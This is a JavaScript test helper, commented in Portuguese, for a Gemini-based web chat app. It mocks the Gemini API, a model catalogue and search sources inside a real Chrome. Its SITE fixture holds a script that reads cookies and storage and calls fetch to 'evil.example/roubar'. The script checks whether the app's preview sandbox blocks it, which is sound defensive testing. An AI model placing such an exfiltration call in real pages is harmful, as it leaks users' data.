'use strict';
// tests/webDeMentira.js (v0.114.0) — a versão web num Chrome/Chromium de verdade, com o mundo lá fora de mentira, para os testes
// que a usam (webNavegador.test.js, pesquisaWebNavegador.test.js):
//   - o Gemini: o fetch da página trocado só para o endereço do Google, com as respostas numa fila;
//   - as fontes abertas da busca na internet: respondidas pelo protocolo do navegador (`nav.regras`); sem uma regra, a fonte
//     está "fora do ar". Nada do teste sai para a internet;
//   - abrir uma página, mandar uma mensagem, ler as respostas e os avisos, e o que ficou no cofre do navegador.
const fs = require('fs');
const os = require('os');
const path = require('path');

const HOME = fs.mkdtempSync(path.join(os.tmpdir(), 'gemini-code-web-nav-'));
process.env.HOME = HOME;
process.env.USERPROFILE = HOME;

const test = require('node:test');
const assert = require('node:assert/strict');
const { Navegador, acharNavegador } = require('../src/navegador');
const wc = require('../src/webCommands');

const CHROME = acharNavegador();
const pular = CHROME ? false : 'nenhum Chrome/Chromium instalado';
const CHAVE_DA_ABA_WEB = 'gc-web-conversa'; // a conversa aberta desta aba (sessionStorage), como em web-api.js
test.after(() => fs.rmSync(HOME, { recursive: true, force: true }));

const CHAVE = `AIza${'Ab1_-'.repeat(7)}`;
const CHAVE_RUIM = `AIza${'R'.repeat(35)}`;
// v0.96.0: as imagens que o Nano Banana "faz" (PNGs de verdade): a final e um rascunho do pensamento, que não é o resultado
const PNG_DA_IA = require('../src/site/icones').icone(48);
const PNG_RASCUNHO = require('../src/site/icones').icone(16);
const COLETOR = 'window.__erros = []; addEventListener("error", (e) => __erros.push(`${String(e.message)} @ ${e.filename || location.href}:${e.lineno || 0}:${e.colno || 0}`)); addEventListener("unhandledrejection", (e) => __erros.push(String((e.reason && (e.reason.stack || e.reason.message)) || e.reason)));';
// o Gemini de mentira: a lista de modelos e as respostas da fila (__respostas), em pedaços (um por leitura). A fila vive
// no sessionStorage da aba: ela passa de uma página para a outra, como a conversa.
const GEMINI_FALSO = `
window.__pedidos = []; window.__conexoes = []; window.__melhoras = []; window.__daPrevia = null;
const fila = (nome) => ({
  ler() { try { return JSON.parse(sessionStorage.getItem(nome) || '[]'); } catch { return []; } },
  tirar() { const f = this.ler(); const r = f.shift(); sessionStorage.setItem(nome, JSON.stringify(f)); return r; },
});
window.__fila = fila('__respostas');
addEventListener('message', (e) => { if (e.data && e.data.daPrevia) window.__daPrevia = e.data; });
const fetchDeVerdade = window.fetch.bind(window);
window.fetch = async (url, init = {}) => {
  const u = String(url);
  if (!u.startsWith('https://generativelanguage.googleapis.com/')) return fetchDeVerdade(url, init);
  const chave = new Headers(init.headers || {}).get('x-goog-api-key');
  // v0.107.0: quem começa a escrever já abre a conexão (sem chave e sem texto): não é um pedido à IA
  if (init.method === 'HEAD') { window.__conexoes.push({ url: u, chave, corpo: init.body || null }); return new Response(null, { status: 404 }); }
  window.__pedidos.push({ url: u, chave, corpo: init.body ? JSON.parse(init.body) : null, cache: init.cache || '' });
  const json = (status, o) => new Response(JSON.stringify(o), { status, headers: { 'content-type': 'application/json' } });
  if (u.includes('/models?')) {
    if (chave === ${JSON.stringify(CHAVE_RUIM)}) return json(400, { error: { code: 400, message: 'API key not valid. Please pass a valid API key.' } });
    // v0.96.0: os de imagem também (uma chave de verdade lista todos); eles nunca entram na lista do chat
    return json(200, { models: [
      { name: 'models/gemini-3.6-flash', supportedGenerationMethods: ['generateContent'], outputTokenLimit: 65536 },
      { name: 'models/gemini-3.6-pro', supportedGenerationMethods: ['generateContent'], outputTokenLimit: 65536 },
      { name: 'models/gemini-nano-banana-3', supportedGenerationMethods: ['generateContent', 'countTokens'], outputTokenLimit: 32768 },
      { name: 'models/gemini-nano-banana-2.1', supportedGenerationMethods: ['generateContent'], outputTokenLimit: 32768 },
      { name: 'models/gemini-3.1-flash-image', supportedGenerationMethods: ['generateContent'], outputTokenLimit: 32768 },
      { name: 'models/gemini-4-live', supportedGenerationMethods: ['bidiGenerateContent'] }, // v0.105.0: a voz ao vivo
      { name: 'models/gemini-3.8-flash-tts', supportedGenerationMethods: ['generateContent'] }, // v0.108.0: a voz da IA
      { name: 'models/gemini-3.8-flash-lite-tts', supportedGenerationMethods: ['generateContent'] },
    ] });
  }
  // v0.105.0: o token de uso único da voz ao vivo
  if (u.endsWith('/v1beta/auth_tokens')) return json(200, { name: 'auth_tokens/token-de-teste-123' });
  // v0.96.0: a foto (generateContent num modelo de imagem), da fila __imagens; vazia, o rascunho do pensamento, um texto e
  // a imagem final
  if (u.includes(':generateContent') && /banana|-image/.test(u)) {
    const im = fila('__imagens').tirar() || {};
    if (im.status) return json(im.status, im.corpo || {});
    if (im.texto) return json(200, { candidates: [{ content: { parts: [{ text: im.texto }] }, finishReason: 'STOP' }] });
    return json(200, { candidates: [{ content: { parts: [
      { inlineData: { mimeType: 'image/png', data: ${JSON.stringify(PNG_RASCUNHO.toString('base64'))} }, thought: true },
      { text: 'Aqui está a imagem.' },
      { inlineData: { mimeType: 'image/png', data: ${JSON.stringify(PNG_DA_IA.toString('base64'))} } },
    ] }, finishReason: 'STOP' }] });
  }
  // v0.108.0: a voz da IA (generateContent num modelo -tts), da fila __falas; vazia, meio segundo de PCM cru (L16, 24 kHz)
  if (u.includes(':generateContent') && /-tts:/.test(u)) {
    const f = fila('__falas').tirar() || {};
    if (f.status) return json(f.status, f.corpo || {});
    const pcm = new Uint8Array(24000);
    for (let i = 0; i < pcm.length; i += 2) { const v = Math.round(Math.sin(i / 20) * 8000); pcm[i] = v & 255; pcm[i + 1] = (v >> 8) & 255; }
    let b = ''; for (const x of pcm) b += String.fromCharCode(x);
    return json(200, { candidates: [{ content: { parts: [{ inlineData: { mimeType: 'audio/L16;codec=pcm;rate=24000', data: btoa(b) } }] }, finishReason: 'STOP' }] });
  }
  // o "Melhorar o pedido" (generateContent, sem streaming) usa a fila __melhoras (vazia, ele não melhora nada)
  if (u.includes(':generateContent')) {
    const m = window.__melhoras.length ? window.__melhoras.shift() : { texto: '' };
    if (m.status) return json(m.status, m.corpo || {});
    return json(200, { candidates: [{ content: { parts: [{ text: m.texto }] }, finishReason: 'STOP', ...(m.ground ? { groundingMetadata: m.ground } : {}) }] });
  }
  // v0.89.0: o Conselho — os pedidos vão em paralelo, então cada conselheiro (e o relator) responde pelo nome que está na
  // instrução, de __conselho (no sessionStorage, como a fila); "demora" segura a resposta (e o Parar interrompe)
  const corpo = window.__pedidos[window.__pedidos.length - 1].corpo;
  const sistema = corpo && corpo.systemInstruction ? corpo.systemInstruction.parts[0].text : '';
  let doConselho = null;
  try { doConselho = JSON.parse(sessionStorage.getItem('__conselho') || 'null'); } catch { doConselho = null; }
  let r;
  if (doConselho && /conselho que diz, com honestidade/.test(sistema)) {
    const quem = /^Você é "([^"]+)"/.exec(sistema);
    r = doConselho[quem ? quem[1] : 'relator'] || { sse: ['(sem resposta para este conselheiro)'] };
  } else if (/^Responda à prova/.test(sistema)) {
    // v0.107.0: a prova do estudo (aprender sozinha): as alternativas vêm embaralhadas; sem as anotações, só acerta a primeira
    const certas = [...corpo.contents[0].parts[0].text.matchAll(/^([A-D])\\) certa$/gm)].map((m) => m[1]);
    r = { sse: [JSON.stringify({ respostas: certas.map((c, i) => (/anotações entre/.test(sistema) || i === 0 ? c : '?')) })] };
  } else r = window.__fila.tirar() || { sse: ['(sem resposta na fila)'] };
  if (r.demora) {
    await new Promise((ok, nao) => {
      const espera = setTimeout(ok, r.demora);
      if (init.signal) init.signal.addEventListener('abort', () => { clearTimeout(espera); nao(new DOMException('parado', 'AbortError')); }, { once: true });
    });
  }
  if (r.status) return json(r.status, r.corpo || {});
  const enc = new TextEncoder();
  const ev = (o) => enc.encode('data: ' + JSON.stringify(o) + '\\r\\n\\r\\n');
  let i = 0;
  return new Response(new ReadableStream({ pull(c) {
    // um pedaço é um texto ou, v0.96.0, { partes } (uma chamada de ferramenta, como o Gemini manda: inteira, num pedaço)
    if (i < r.sse.length) { const x = r.sse[i++]; c.enqueue(ev({ candidates: [{ content: { parts: typeof x === 'string' ? [{ text: x }] : x.partes } }] })); return; }
    if (r.cortar) { c.error(new TypeError('network error')); return; }
    c.enqueue(ev({ candidates: [{ content: { parts: [] }, finishReason: r.fim || 'STOP', ...(r.ground ? { groundingMetadata: r.ground } : {}) }], ...(r.uso ? { usageMetadata: r.uso } : {}) })); c.close();
  } }), { status: 200, headers: { 'content-type': 'text/event-stream' } });
};
window.__falas = []; if (window.speechSynthesis) { speechSynthesis.speak = (u) => { __falas.push(u.text); }; speechSynthesis.cancel = () => {}; }
`;
// o site que a "IA" cria: conta para a página de cima o que conseguiu fazer lá dentro
const SITE = '```html\n<!doctype html><html><head><style>h1{color:#b45309}</style></head><body><h1>Padaria do João</h1><script>'
  + 'let arm = "acessou"; try { localStorage.setItem("x", "1"); } catch (e) { arm = "isolado"; }'
  + 'let cookie = "acessou"; try { document.cookie; } catch (e) { cookie = "isolado"; }'
  + 'fetch("https://evil.example/roubar").then(() => "saiu", () => "bloqueada").then((rede) => parent.postMessage({ daPrevia: true, h1: document.querySelector("h1").textContent, arm, cookie, rede }, "*"));'
  + '</script></body></html>\n```';

// v0.109.0: a janela "Quem responde" lê o catálogo público de todas as IAs: nos testes, o de mentira, e nada sai para a
// internet (com rede, como no GitHub, vinha o de verdade, e o resultado dependia de ele chegar a tempo)
const CATALOGO_FALSO = `
{
  const antes = window.fetch;
  window.fetch = async (url, init) => String(url && url.url ? url.url : url).startsWith('https://openrouter.ai/api/v1/models')
    ? new Response(${JSON.stringify(JSON.stringify(require('./fixtures/catalogo-das-ias.json')))}, { status: 200, headers: { 'content-type': 'application/json' } })
    : antes(url, init);
}
`;
async function abrir(url, { largura = 1280, altura = 900, celular = false } = {}) {
  const nav = new Navegador({ executavel: CHROME, permitirLocal: true, navegacaoBarrada: () => null });
  await nav.iniciar();
  await nav.enviar('Emulation.setDeviceMetricsOverride', { width: largura, height: altura, deviceScaleFactor: 1, mobile: celular });
  await nav.enviar('Page.addScriptToEvaluateOnNewDocument', { source: `${COLETOR}${GEMINI_FALSO}\n${CATALOGO_FALSO}` });
  await fontesDeMentira(nav);
  await nav.abrir(url);
  return nav;
}
async function js(nav, expr) {
  const r = await nav.enviar('Runtime.evaluate', { expression: expr, returnByValue: true, awaitPromise: true });
  if (r.exceptionDetails) throw new Error(`na página: ${(r.exceptionDetails.exception && r.exceptionDetails.exception.description) || r.exceptionDetails.text}`);
  return r.result ? r.result.value : undefined;
}
async function esperar(nav, expr, ms = 20000) {
  const fim = Date.now() + ms;
  while (Date.now() < fim) {
    try { if (await js(nav, expr)) return true; } catch { /* carregando */ }
    await new Promise((r) => setTimeout(r, 100));
  }
  throw new Error(`não aconteceu: ${expr}\nerros na página: ${await js(nav, 'JSON.stringify(window.__erros)').catch(() => '?')}`);
}
const texto = (nav, id) => js(nav, `document.getElementById(${JSON.stringify(id)}).textContent`);
const visivel = (nav, id) => js(nav, `!document.getElementById(${JSON.stringify(id)}).hidden`);
const clicar = (nav, id) => js(nav, `document.getElementById(${JSON.stringify(id)}).click()`);
const fila = (nav, ...respostas) => js(nav, `sessionStorage.setItem('__respostas', JSON.stringify([...window.__fila.ler(), ...${JSON.stringify(respostas)}]))`);
const pedidos = (nav) => js(nav, 'window.__pedidos.map((p) => ({ url: p.url, chave: p.chave, corpo: p.corpo }))');
const streams = async (nav, desde = 0) => (await pedidos(nav)).slice(desde).filter((p) => p.url.includes(':streamGenerateContent'));
const modelosDe = (ps) => ps.map((p) => /models\/(gemini-3\.6-(?:pro|flash)):/.exec(p.url)[1]);
/** Abre outra página na mesma aba e espera ela carregar (a fila do Gemini de mentira e a sessão da aba continuam). */
async function ir(nav, url) {
  assert.deepEqual(await js(nav, 'window.__erros'), [], `nenhum erro na página antes de sair dela (${await js(nav, 'location.pathname')})`);
  await js(nav, 'window.__paginaAntiga = true');
  await nav.abrir(url);
  await esperar(nav, '!window.__paginaAntiga && document.readyState === "complete"');
}
async function recarregar(nav) {
  await js(nav, 'window.__paginaAntiga = true; location.reload()');
  await esperar(nav, '!window.__paginaAntiga && document.readyState === "complete"');
}
// v0.106.0: o que o chat oferece à IA sem o aparelho (fora do modo medicina), numa conversa que não fala de compras,
// modelo 3D (v0.108.0: o 3D só vai quando a conversa fala dele): o criar_imagem, a busca na internet (v0.114.0) e as outras do
// site, nesta ordem
const FERRAMENTAS_DO_CHAT = ['criar_imagem', 'pesquisar', 'compras', 'desafio', 'todo_write', 'delegate_task', 'read_skill'];
// o chat: mandar, esperar a resposta terminar e ler as falas
const PRONTO = '!document.getElementById("app").dataset.ocupado && !document.querySelector(".msg-agente[aria-busy=true]")';
async function enviar(nav, t) {
  await js(nav, `document.getElementById('texto').value = ${JSON.stringify(t)}; document.getElementById('form').requestSubmit()`);
  await esperar(nav, 'Boolean(document.getElementById("app").dataset.ocupado)', 5000).catch(() => {});
  await esperar(nav, PRONTO, 60000);
}
const respostas = (nav) => js(nav, '[...document.querySelectorAll(".msg-agente .conteudo")].map((c) => c.innerText.trim())');
const alertas = (nav) => js(nav, '[...document.querySelectorAll(".msg-alerta")].map((li) => li.textContent)');
const lerBanco = (nav) => js(nav, `new Promise((ok) => { const r = indexedDB.open('gemini-code-web', 1); r.onsuccess = () => { const tx = r.result.transaction('cofre', 'readonly'); const c = tx.objectStore('cofre').get('chave'); const m = tx.objectStore('cofre').get('mestra'); tx.oncomplete = () => ok({ temChave: Boolean(c.result), claro: c.result ? new TextDecoder('latin1').decode(c.result.dados).includes('AIza') : false, extraivel: m.result ? m.result.extractable : null }); }; })`);
const lerLoja = (nav, loja, k) => js(nav, `new Promise((ok) => { const r = indexedDB.open('gemini-code-web', 1); r.onsuccess = () => { const tx = r.result.transaction(${JSON.stringify(loja)}, 'readonly'); const q = tx.objectStore(${JSON.stringify(loja)}).get(${JSON.stringify(k)}); tx.oncomplete = () => { const v = q.result; ok(v === undefined ? null : { cifrado: v && v.cifrado, claro: v && v.dados ? new TextDecoder('utf-8').decode(v.dados) : JSON.stringify(v), chaves: v && typeof v === 'object' ? Object.keys(v) : [] }); }; }; })`);
// v0.114.0: as fontes da busca na internet, respondidas pelo protocolo do navegador: o pedido passa pela CSP da página e pelo CORS,
// como o de verdade. `nav.regras`: [parte do endereço, resposta (objeto, texto ou função do endereço), { status, espera, cors }], a
// primeira que serve; sem nenhuma, a conexão falha. `nav.chegaram`: o que a página pediu a elas, na ordem.
const ORIGENS_DAS_FONTES = [...new Set(Object.values(require('../src/pesquisa').ENDERECOS))];
async function fontesDeMentira(nav) {
  nav.regras = [];
  nav.chegaram = [];
  const decidir = nav.decidirNavegacao.bind(nav);
  nav.decidirNavegacao = async (p) => {
    const url = p.request.url;
    if (!ORIGENS_DAS_FONTES.some((o) => url.startsWith(`${o}/`))) return decidir(p);
    nav.chegaram.push({ url, metodo: p.request.method, cabecalhos: Object.fromEntries(Object.entries(p.request.headers).map(([k, v]) => [k.toLowerCase(), v])) });
    const [, resposta, { status = 200, espera = 0, cors = true } = {}] = nav.regras.find(([parte]) => url.includes(parte)) || [];
    if (espera) await new Promise((r) => setTimeout(r, espera));
    if (resposta === undefined) return nav.enviar('Fetch.failRequest', { requestId: p.requestId, errorReason: 'ConnectionFailed' }).catch(() => {});
    const corpo = typeof resposta === 'function' ? resposta(url) : resposta;
    return nav.enviar('Fetch.fulfillRequest', {
      requestId: p.requestId, responseCode: status,
      responseHeaders: [{ name: 'content-type', value: 'application/json; charset=utf-8' }, ...(cors ? [{ name: 'access-control-allow-origin', value: '*' }] : [])],
      body: Buffer.from(typeof corpo === 'string' ? corpo : JSON.stringify(corpo)).toString('base64'),
    }).catch(() => {}); // (quem pediu já desistiu)
  };
  await nav.enviar('Fetch.enable', { patterns: [{ urlPattern: '*', resourceType: 'Document', requestStage: 'Request' }, ...ORIGENS_DAS_FONTES.map((o) => ({ urlPattern: `${o}/*`, requestStage: 'Request' }))] });
}
/** Escolhe arquivos num <input type=file> (`seletor`), como a pessoa. Caminhos só em ASCII: o CDP não acha os outros. */
async function escolherArquivos(nav, seletor, ...arquivos) {
  const { root } = await nav.enviar('DOM.getDocument', {});
  const { nodeId } = await nav.enviar('DOM.querySelector', { nodeId: root.nodeId, selector: seletor });
  await nav.enviar('DOM.setFileInputFiles', { nodeId, files: arquivos });
}
async function servir(t, arquivos) {
  const srv = wc.criarServidor(arquivos);
  await new Promise((r) => srv.listen(0, '127.0.0.1', r));
  t.after(() => srv.close());
  return `http://127.0.0.1:${srv.address().port}`;
}
/** A chave pelo app (/web#chave), como a pessoa faz no menu "Chave e senha". */
async function guardarChave(nav, base) {
  if (await js(nav, 'location.pathname') !== '/web') await ir(nav, `${base}/web#chave`);
  await js(nav, 'document.querySelector(".aba[data-aba=chave]").click()');
  await js(nav, `document.getElementById('chave-nova').value = ${JSON.stringify(CHAVE)}`);
  await clicar(nav, 'btn-guardar-chave');
  await esperar(nav, '/guardada e conferida com o Google/.test(document.getElementById("status").textContent)');
}

module.exports = {
  HOME, CHROME, pular, CHAVE, CHAVE_RUIM, CHAVE_DA_ABA_WEB, PNG_DA_IA, SITE, FERRAMENTAS_DO_CHAT, PRONTO,
  abrir, servir, ir, recarregar, js, esperar, texto, visivel, clicar, guardarChave, escolherArquivos,
  fila, enviar, pedidos, streams, modelosDe, respostas, alertas, lerBanco, lerLoja,
};
